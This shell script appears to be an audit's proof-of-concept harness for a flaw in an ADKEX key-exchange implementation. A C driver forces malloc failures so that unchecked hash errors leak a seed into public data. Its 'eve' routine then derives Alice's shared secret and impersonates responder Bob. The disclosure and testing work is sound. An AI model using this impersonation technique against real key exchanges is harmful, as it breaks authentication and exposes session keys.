#!/bin/sh
# kex-01-9 (GH #414): All 12 ADKEX dkecca.c copies discard error returns from
# dke_xof (auxfunc.c:pseudoXOF) and dke_kem_kdf (auxfunc.c:pseudohash_512 at
# ADKEX-512). Inside kex_generate_pass1_msg_a, DKE_CCA_keygen_derand leaves
# public matrix A_M1 directly overlapping DKE_CCA_enc_derand's unwritten stack
# buffer r[0..DKE_SEEDBYTES-1] on Reference ADKEX-{128,256,512} under shipped
# build.sh GCC -O2, GCC -O3, and x86-64 Clang -O2 (A_off=2016/8160/16288, plus
# ADKEX-512 at harness Makefile -fno-omit-frame-pointer flags A_off=16304),
# enabling 100% active responder impersonation of static Bob (pk_B) to honest
# Alice from public (pk_B, m1) alone (rc=0, ss_alice == ss_eve) on a single
# fixed-size pseudoXOF OOM. Also verifies ADKEX-512 pseudohash_512 OOM leaving
# sta/stb slices untouched (0xA5) or copying uninitialized stack k[] (silent
# disagreement).
set -eu
ROOT="${NGCC_ROOT:-$(cd "$(dirname "$0")/.." && pwd)}"
cd "$ROOT" || exit 2
ID=kex-01-9
bad() { echo "NOT CONFIRMED $ID: $1"; exit 1; }

IMPL="kex-01/Implementations"
for N in 128 256 512; do
    for T in Reference_Implementation Optimized_Implementation \
             Additional_Implementation/AArch64_NEON Additional_Implementation/Cortex-M4; do
        D="$IMPL/$T/ADKEX-$N"
        grep -Fq '    dke_xof((unsigned long long)(DKE_SEEDBYTES + DKE_N / 8) * 8,' "$D/dkecca.c" &&
        grep -Fq 'static void dke_kem_kdf(uint8_t out[DKE_SSBYTES],' "$D/dkecca.c" &&
        grep -Fq '    DKE_CCA_keygen_derand(m1, sk_e, coins);' "$D/adkex_derand.c" &&
        grep -Fq '    DKE_CCA_enc_derand(m1 + ADKEX_PKBITS / 8, ss_s, pk_B,' "$D/adkex_derand.c" &&
        grep -Fq 'return MEMORY_ALLOCATION_FAILED;' "$D/auxfunc.c" ||
            bad "$D differs from archive"
    done
done
echo "source: all 12 ADKEX trees discard dke_xof and dke_kem_kdf errors in dkecca.c"

command -v gcc >/dev/null 2>&1 || { echo "SKIP $ID: gcc unavailable"; exit 77; }
CL=""
for c in /usr/bin/clang clang-21 clang; do
    if command -v "$c" >/dev/null 2>&1 && "$c" -dumpmachine 2>/dev/null | grep -q '^x86_64'; then
        CL="$c"
        break
    fi
done

TMPDIR="${TMPDIR:-/tmp}"
WORK="$(mktemp -d "$TMPDIR/ngcc-kex01-9.XXXXXX")" || exit 2
trap 'rm -rf -- "$WORK"' EXIT HUP INT TERM

cat >"$WORK/drv.c" <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include "KEX_AlgorithmInstance.h"
#include "ADKEX_parameters.h"
#include "parameters.h"
#include "dkecca.h"
#include "dkecpa.h"
#include "poly.h"
#include "polyvec.h"
#include "packing.h"
#include "random_sampling.h"
#include "dke_utils.h"
#include "dke_hash.h"
#include "auxfunc.h"
#include "drng.h"

DRNG_ctx drng_algorithm;
extern void *__real_malloc(size_t sz);

static int g_arm = 0;
static int g_call_idx = 0;
static int g_fail_idx = 0;
static int g_failed_hits = 0;
static size_t g_failed_sz = 0;

void *__wrap_malloc(size_t sz) {
    if (g_arm) {
        g_call_idx++;
        if (g_fail_idx > 0 && g_call_idx == g_fail_idx) {
            g_failed_hits++;
            g_failed_sz = sz;
            return NULL;
        }
    }
    return __real_malloc(sz);
}

static void arm_fail(int idx) {
    g_call_idx = 0;
    g_fail_idx = idx;
    g_failed_hits = 0;
    g_failed_sz = 0;
    g_arm = 1;
}

static void disarm_fail(void) {
    g_arm = 0;
}

static void eve_kem_kdf(uint8_t out[DKE_SSBYTES], const uint8_t *in, size_t in_bytes) {
#if DKE_SSBYTES == 32
    sm3hash(256, in, (unsigned long long)in_bytes * 8, out);
#else
    pseudohash(512, in, (unsigned long long)in_bytes * 8, out);
#endif
}

static void eve_transcript(uint8_t T[ADKEX_SSBITS / 8],
                           const uint8_t pk_B[ADKEX_PKBITS / 8],
                           const uint8_t m1[ADKEX_M1_BITS / 8],
                           const uint8_t m2[ADKEX_M2_BITS / 8]) {
    uint8_t buf[ADKEX_TRANSCRIPT_BITS / 8];
    uint8_t *p = buf;
    memcpy(p, ADKEX_LABEL, ADKEX_LABEL_BITS / 8); p += ADKEX_LABEL_BITS / 8;
    memcpy(p, pk_B,        ADKEX_PKBITS     / 8); p += ADKEX_PKBITS     / 8;
    memcpy(p, m1,          ADKEX_M1_BITS    / 8); p += ADKEX_M1_BITS    / 8;
    memcpy(p, m2,          ADKEX_M2_BITS    / 8);
    ADKEX_KDF(ADKEX_KDF_OUTBITS, buf, ADKEX_TRANSCRIPT_BITS, T);
}

/* Active responder impersonation using ONLY public (pk_B, m1). */
static int eve_impersonate_from_public(const uint8_t *pk_B, const uint8_t *m1,
                                       uint8_t *m2_eve, uint8_t *ss_eve,
                                       int *found_off) {
    const uint8_t *M_1  = m1;
    const uint8_t *ct_S = m1 + DKE_PKBYTES;
    const uint8_t *rho_M1 = M_1 + DKE_PKBYTES - DKE_SEEDBYTES;

    polyvec A_M1[DKE_K];
    gen_a(A_M1, rho_M1);

    polyvec pA_B, AT_B[DKE_K], pB_obs;
    uint8_t rho_B[DKE_SEEDBYTES];
    uint8_t sig_obs[DKE_SIGNALBYTES];
    DKE_unpackpk(&pA_B, rho_B, pk_B);
    gen_at(AT_B, rho_B);
    DKE_CPA_unpackciphertext(&pB_obs, sig_obs, ct_S);

    const uint8_t *A_bytes = (const uint8_t *)A_M1;
    size_t A_len = sizeof(A_M1);
    size_t start_off = (A_len > 256) ? (A_len - 256) : 0;

    int match_off = -1;
    polyvec sB, eB, pB_cand;
    poly kB, e;
    uint8_t ct_cand[DKE_CPA_CTBYTES];

    /* Scan 16-byte aligned tail window of public A_M1 (covers all frame alignments). */
    for (size_t off = A_len - DKE_SEEDBYTES; ; off -= 16) {
        const uint8_t *r_seed = A_bytes + off;
        unsigned int i, nonce = 0;
        for (i = 0; i < DKE_K; i++) DKE_getsecretB(&sB.vec[i], r_seed, nonce++);
        for (i = 0; i < DKE_K; i++) DKE_geterrorB(&eB.vec[i], r_seed, nonce++);
        DKE_polyvec_ntt(&sB);
        for (i = 0; i < DKE_K; i++) {
            DKE_polyvec_basemul_acc_montgomery(&pB_cand.vec[i], &AT_B[i], &sB);
            DKE_poly_invntt_tomont(&pB_cand.vec[i]);
            DKE_poly_add(&pB_cand.vec[i], &pB_cand.vec[i], &eB.vec[i]);
            DKE_poly_reduce(&pB_cand.vec[i]);
        }
        DKE_CPA_packciphertext(ct_cand, &pB_cand, sig_obs);
        if (memcmp(ct_cand, ct_S, DKE_CPA_CTBYTES - DKE_SIGNALBYTES) == 0) {
            DKE_polyvec_basemul_acc_montgomery(&kB, &pA_B, &sB);
            DKE_poly_invntt_tomont(&kB);
            DKE_geterrorA(&e, r_seed, nonce++);
            DKE_poly_add(&kB, &kB, &e);
            DKE_poly_scale2(&kB);
            DKE_poly_reduce(&kB);
            match_off = (int)off;
            break;
        }
        if (off < start_off + 16) break;
    }

    if (match_off < 0) {
        *found_off = -1;
        return 0;
    }

    uint8_t cpa_ss[DKE_SSBYTES], ss_s_eve[DKE_SSBYTES], ss_e_eve[DKE_SSBYTES];
    DKE_derive_ss(cpa_ss, &kB, sig_obs);
    eve_kem_kdf(ss_s_eve, cpa_ss, DKE_SSBYTES);

    uint8_t eve_coins[DKE_SEEDBYTES];
    for (size_t i = 0; i < DKE_SEEDBYTES; i++) eve_coins[i] = (uint8_t)(0xE1 + i);
    DKE_CCA_enc_derand(m2_eve, ss_e_eve, M_1, eve_coins);

    uint8_t kdf_in[3 * DKE_SSBYTES];
    memcpy(kdf_in, ss_e_eve, DKE_SSBYTES);
    memcpy(kdf_in + DKE_SSBYTES, ss_s_eve, DKE_SSBYTES);
    eve_transcript(kdf_in + 2 * DKE_SSBYTES, pk_B, m1, m2_eve);
    ADKEX_KDF(ADKEX_KDF_OUTBITS, kdf_in, 3 * ADKEX_SSBITS, ss_eve);

    *found_off = match_off;
    return 1;
}

static int run_impersonate(int trial, int fail_idx) {
    unsigned long long pkl = kex_get_pk_len_bytes();
    unsigned long long skl = kex_get_sk_len_bytes();
    unsigned long long stal = kex_get_sta_len_bytes();
    unsigned long long stbl = kex_get_stb_len_bytes();
    unsigned long long ssl = kex_get_ss_len_bytes();
    unsigned long long m1l = ADKEX_M1_BITS / 8;
    unsigned long long m2l = ADKEX_M2_BITS / 8;

    uint8_t *pk_B = calloc(1, pkl), *sk_B = calloc(1, skl);
    uint8_t *sta = calloc(1, stal), *stb = calloc(1, stbl);
    uint8_t *m1 = calloc(1, m1l), *m2 = calloc(1, m2l);
    uint8_t *ss_a = calloc(1, ssl), *ss_b = calloc(1, ssl), *ss_eve = calloc(1, ssl);
    unsigned char seed[48];

    for (size_t i = 0; i < sizeof(seed); i++) seed[i] = (unsigned char)(0x10 + trial * 19 + i * 3);
    init_random_number(&drng_algorithm, seed, sizeof(seed));
    if (kex_init_b(pk_B, &pkl, sk_B, &skl, stb, &stbl) != 0) return 2;

    for (size_t i = 0; i < sizeof(seed); i++) seed[i] = (unsigned char)(0x70 + trial * 29 + i * 5);
    init_random_number(&drng_algorithm, seed, sizeof(seed));
    arm_fail(fail_idx);
    int rc_p1 = kex_generate_pass1_msg_a(NULL, 0, pk_B, pkl, sta, &stal, m1, &m1l);
    disarm_fail();

    int found_off = -1;
    int recovered = eve_impersonate_from_public(pk_B, m1, m2, ss_eve, &found_off);
    int imp_ok = 0;
    int rc_da = -99;
    if (recovered) {
        unsigned long long ssa_l = ssl;
        rc_da = kex_derive_ss_a(NULL, 0, pk_B, pkl, m2, m2l, sta, stal, ss_a, &ssa_l);
        if (rc_p1 == 0 && rc_da == 0 && memcmp(ss_a, ss_eve, ssl) == 0)
            imp_ok = 1;
    } else if (fail_idx == 0) {
        /* Negative control: unfaulted handshake completes honestly with Bob. */
        unsigned long long ssa_l = ssl, ssb_l = ssl, m2_out = m2l;
        int rc_p2 = kex_generate_pass2_msg_b(sk_B, skl, NULL, 0, m1, m1l, stb, &stbl, m2, &m2_out);
        rc_da = kex_derive_ss_a(NULL, 0, pk_B, pkl, m2, m2_out, sta, stal, ss_a, &ssa_l);
        int rc_db = kex_derive_ss_b(sk_B, skl, NULL, 0, m1, m1l, stb, stbl, ss_b, &ssb_l);
        if (rc_p1 != 0 || rc_p2 != 1 || rc_da != 0 || rc_db != 0 || memcmp(ss_a, ss_b, ssl) != 0)
            return 3;
    }

    printf("trial=%d fail_idx=%d hits=%d fail_sz=%zu rc_p1=%d rc_da=%d A_off=%d IMPERSONATED=%d\n",
           trial, fail_idx, g_failed_hits, g_failed_sz, rc_p1, rc_da, found_off, imp_ok);

    free(pk_B); free(sk_B); free(sta); free(stb);
    free(m1); free(m2); free(ss_a); free(ss_b); free(ss_eve);
    return 0;
}

#if ADKEX_MODE == 512
static int all_byte(const uint8_t *p, size_t n, uint8_t v) {
    for (size_t i = 0; i < n; i++) if (p[i] != v) return 0;
    return 1;
}

static int run_kdf512(void) {
    unsigned long long pkl = kex_get_pk_len_bytes(), skl = kex_get_sk_len_bytes();
    unsigned long long stal = kex_get_sta_len_bytes(), stbl = kex_get_stb_len_bytes();
    unsigned long long ssl = kex_get_ss_len_bytes();
    unsigned long long m1l = ADKEX_M1_BITS / 8, m2l = ADKEX_M2_BITS / 8;

    uint8_t *pk_B = calloc(1, pkl), *sk_B = calloc(1, skl);
    uint8_t *sta = malloc(stal), *stb = malloc(stbl), *stb_ok = malloc(stbl);
    uint8_t *m1 = calloc(1, m1l), *m1_ok = calloc(1, m1l), *m1_bad = calloc(1, m1l);
    uint8_t *m2 = calloc(1, m2l), *ss_a = calloc(1, ssl), *ss_b = calloc(1, ssl);
    unsigned char seed[48];

    for (size_t i = 0; i < sizeof(seed); i++) seed[i] = (unsigned char)(0x42 + i * 7);
    init_random_number(&drng_algorithm, seed, sizeof(seed));
    if (kex_init_b(pk_B, &pkl, sk_B, &skl, stb, &stbl) != 0) return 2;

    /* Unfaulted reference pass1 + pass2. */
    for (size_t i = 0; i < sizeof(seed); i++) seed[i] = (unsigned char)(0x99 + i * 3);
    init_random_number(&drng_algorithm, seed, sizeof(seed));
    memset(sta, 0xA5, stal);
    if (kex_generate_pass1_msg_a(NULL, 0, pk_B, pkl, sta, &stal, m1_ok, &m1l) != 0) return 3;
    memset(stb_ok, 0xA5, stbl);
    if (kex_generate_pass2_msg_b(sk_B, skl, NULL, 0, m1_ok, m1l, stb_ok, &stbl, m2, &m2l) != 1) return 4;

    /* 1. pass1 pseudohash_512 OOM (idx=5, 66 B): sta ss_s slice stays 0xA5, rc=0, agree=0. */
    init_random_number(&drng_algorithm, seed, sizeof(seed));
    memset(sta, 0xA5, stal);
    arm_fail(5);
    int r1 = kex_generate_pass1_msg_a(NULL, 0, pk_B, pkl, sta, &stal, m1, &m1l);
    disarm_fail();
    int sta_a5 = all_byte(sta + ADKEX_STA_OFF_SS_S_BITS / 8, ssl, 0xA5);
    int m1_eq = (memcmp(m1, m1_ok, m1l) == 0);
    unsigned long long ssa_l = ssl, ssb_l = ssl;
    int r2 = kex_generate_pass2_msg_b(sk_B, skl, NULL, 0, m1, m1l, stb, &stbl, m2, &m2l);
    int r3 = kex_derive_ss_a(NULL, 0, pk_B, pkl, m2, m2l, sta, stal, ss_a, &ssa_l);
    int r4 = kex_derive_ss_b(sk_B, skl, NULL, 0, m1, m1l, stb, stbl, ss_b, &ssb_l);
    int ag1 = (memcmp(ss_a, ss_b, ssl) == 0);
    printf("kdf512 pass1_kdf(idx=5,sz=%zu): rc=(%d,%d,%d,%d) sta_ssS_all_A5=%d m1_eq_ok=%d agree=%d\n",
           g_failed_sz, r1, r2, r3, r4, sta_a5, m1_eq, ag1);
    if (r1 != 0 || r2 != 1 || r3 != 0 || r4 != 0 || !sta_a5 || !m1_eq || ag1) return 10;

    /* 2. pass2 enc pseudohash_512 OOM (idx=3, 66 B): stb ss_e slice stays 0xA5, rc=1, agree=0. */
    memset(stb, 0xA5, stbl);
    arm_fail(3);
    r2 = kex_generate_pass2_msg_b(sk_B, skl, NULL, 0, m1_ok, m1l, stb, &stbl, m2, &m2l);
    disarm_fail();
    int stb_e_a5 = all_byte(stb + ADKEX_STB_OFF_SS_E_BITS / 8, ssl, 0xA5);
    init_random_number(&drng_algorithm, seed, sizeof(seed));
    memset(sta, 0xA5, stal);
    kex_generate_pass1_msg_a(NULL, 0, pk_B, pkl, sta, &stal, m1, &m1l);
    r3 = kex_derive_ss_a(NULL, 0, pk_B, pkl, m2, m2l, sta, stal, ss_a, &ssa_l);
    r4 = kex_derive_ss_b(sk_B, skl, NULL, 0, m1_ok, m1l, stb, stbl, ss_b, &ssb_l);
    int ag2 = (memcmp(ss_a, ss_b, ssl) == 0);
    printf("kdf512 pass2_enc_kdf(idx=3,sz=%zu): rc=(%d,%d,%d) stb_ssE_all_A5=%d agree=%d\n",
           g_failed_sz, r2, r3, r4, stb_e_a5, ag2);
    if (r2 != 1 || r3 != 0 || r4 != 0 || !stb_e_a5 || ag2) return 11;

    /* 3. pass2 invalid ct_S rejection KDF OOM (idx=11, 130 B): stb ss_s slice stays 0xA5. */
    memcpy(m1_bad, m1_ok, m1l);
    m1_bad[DKE_PKBYTES] ^= 0x01;
    memset(stb, 0xA5, stbl);
    arm_fail(11);
    r2 = kex_generate_pass2_msg_b(sk_B, skl, NULL, 0, m1_bad, m1l, stb, &stbl, m2, &m2l);
    disarm_fail();
    int stb_s_a5 = all_byte(stb + ADKEX_STB_OFF_SS_S_BITS / 8, ssl, 0xA5);
    printf("kdf512 pass2_rej_kdf(idx=11,sz=%zu): rc=%d stb_ssS_all_A5=%d\n",
           g_failed_sz, r2, stb_s_a5);
    if (r2 != 1 || !stb_s_a5) return 12;

    /* 4. pass2 valid ct_S nested re-enc KDF OOM (idx=8, 66 B): DKE_cmov copies stack k[]. */
    memset(stb, 0xA5, stbl);
    arm_fail(8);
    r2 = kex_generate_pass2_msg_b(sk_B, skl, NULL, 0, m1_ok, m1l, stb, &stbl, m2, &m2l);
    disarm_fail();
    int stb_s_diff = (memcmp(stb + ADKEX_STB_OFF_SS_S_BITS / 8,
                             stb_ok + ADKEX_STB_OFF_SS_S_BITS / 8, ssl) != 0);
    printf("kdf512 pass2_reenc_kdf(idx=8,sz=%zu): rc=%d stb_ssS_vs_ok_diff=%d\n",
           g_failed_sz, r2, stb_s_diff);
    if (r2 != 1 || !stb_s_diff) return 13;

    free(pk_B); free(sk_B); free(sta); free(stb); free(stb_ok);
    free(m1); free(m1_ok); free(m1_bad); free(m2); free(ss_a); free(ss_b);
    return 0;
}
#endif

int main(int argc, char **argv) {
    if (argc >= 2 && strcmp(argv[1], "kdf512") == 0) {
#if ADKEX_MODE == 512
        return run_kdf512();
#else
        return 1;
#endif
    }
    int trial = (argc >= 2) ? atoi(argv[1]) : 1;
    int fail_idx = (argc >= 3) ? atoi(argv[2]) : 0;
    return run_impersonate(trial, fail_idx);
}
EOF

SRCS="sm3 dke_sm3 dke_hash reduce ntt poly polyvec random_sampling dke_utils packing verify dkecpa dkecca drng auxfunc adkex_derand KEX_AlgorithmInstance"

build_one() {
    tag="$1"; cc="$2"; opt="$3"; N="$4"
    D="$IMPL/Reference_Implementation/ADKEX-$N"
    S=""
    for f in $SRCS; do S="$S $D/$f.c"; done
    # shellcheck disable=SC2086
    "$cc" -std=c99 $opt -w -fcommon -DADKEX_MODE=$N -DDKE_MODE=$N -DDKE_HASH=0 -DDKE_RANDOM=0 \
        -DDKE_FORCE_SCALAR -I"$D" -Wl,--wrap=malloc "$WORK/drv.c" $S -o "$WORK/${tag}_$N" -lm \
        >"$WORK/${tag}_$N.log" 2>&1
}

for N in 128 256 512; do
    build_one gcc_O2 gcc "-O2" "$N" &
    build_one gcc_O3 gcc "-O3" "$N" &
    if [ -n "$CL" ]; then
        build_one clang_O2 "$CL" "-O2" "$N" &
    fi
done
build_one gcc_mk gcc "-O2 -fno-omit-frame-pointer" 512 &
wait

check_cfg() {
    tag="$1"; N="$2"; want_off="$3"; trials="$4"
    bin="$WORK/${tag}_$N"
    [ -x "$bin" ] || { cat "$WORK/${tag}_$N.log"; bad "$tag ADKEX-$N build failed"; }
    # Unfaulted negative control (fresh process)
    ctl="$("$bin" 0 0)" || bad "$tag ADKEX-$N control failed"
    case "$ctl" in *"hits=0 "*"A_off=-1 IMPERSONATED=0") ;; *) bad "$tag ADKEX-$N control unexpected: $ctl" ;; esac
    # Faulted fresh processes for both pseudoXOF allocations (idx=3 and idx=4)
    ok3=0; ok4=0
    t=1
    while [ "$t" -le "$trials" ]; do
        o3="$("$bin" "$t" 3 2>/dev/null)" || bad "$tag ADKEX-$N idx=3 run failed"
        case "$o3" in *"hits=1 "*"rc_p1=0 rc_da=0 A_off=$want_off IMPERSONATED=1") ok3=$((ok3 + 1)) ;; esac
        o4="$("$bin" "$t" 4 2>/dev/null)" || bad "$tag ADKEX-$N idx=4 run failed"
        case "$o4" in *"hits=1 "*"rc_p1=0 rc_da=0 A_off=$want_off IMPERSONATED=1") ok4=$((ok4 + 1)) ;; esac
        t=$((t + 1))
    done
    echo "$tag ADKEX-$N: control=0/1 idx3=$ok3/$trials idx4=$ok4/$trials (A_off=$want_off)"
    [ "$ok3" -eq "$trials" ] && [ "$ok4" -eq "$trials" ] ||
        bad "$tag ADKEX-$N impersonation rate below 100% ($ok3/$trials, $ok4/$trials)"
}

for spec in 128:2016 256:8160 512:16288; do
    N="${spec%%:*}"; off="${spec#*:}"
    check_cfg gcc_O2 "$N" "$off" 5
    check_cfg gcc_O3 "$N" "$off" 5
    if [ -n "$CL" ]; then
        check_cfg clang_O2 "$N" "$off" 5
    fi
done
check_cfg gcc_mk 512 16304 2

# Verify ADKEX-512 pseudohash_512 OOM paths in dkecca.c
"$WORK/gcc_O2_512" kdf512 2>/dev/null || bad "ADKEX-512 pseudohash_512 OOM check failed"

echo "CONFIRMED $ID: fixed-size pseudoXOF OOM in kex_generate_pass1_msg_a leaks public A_M1 into r_seed and enables 100% active responder impersonation from public (pk_B, m1) alone (rc=0, ss_alice==ss_eve), and ADKEX-512 pseudohash_512 OOM leaves sta/stb slices untouched or copies stack k[]"
exit 0
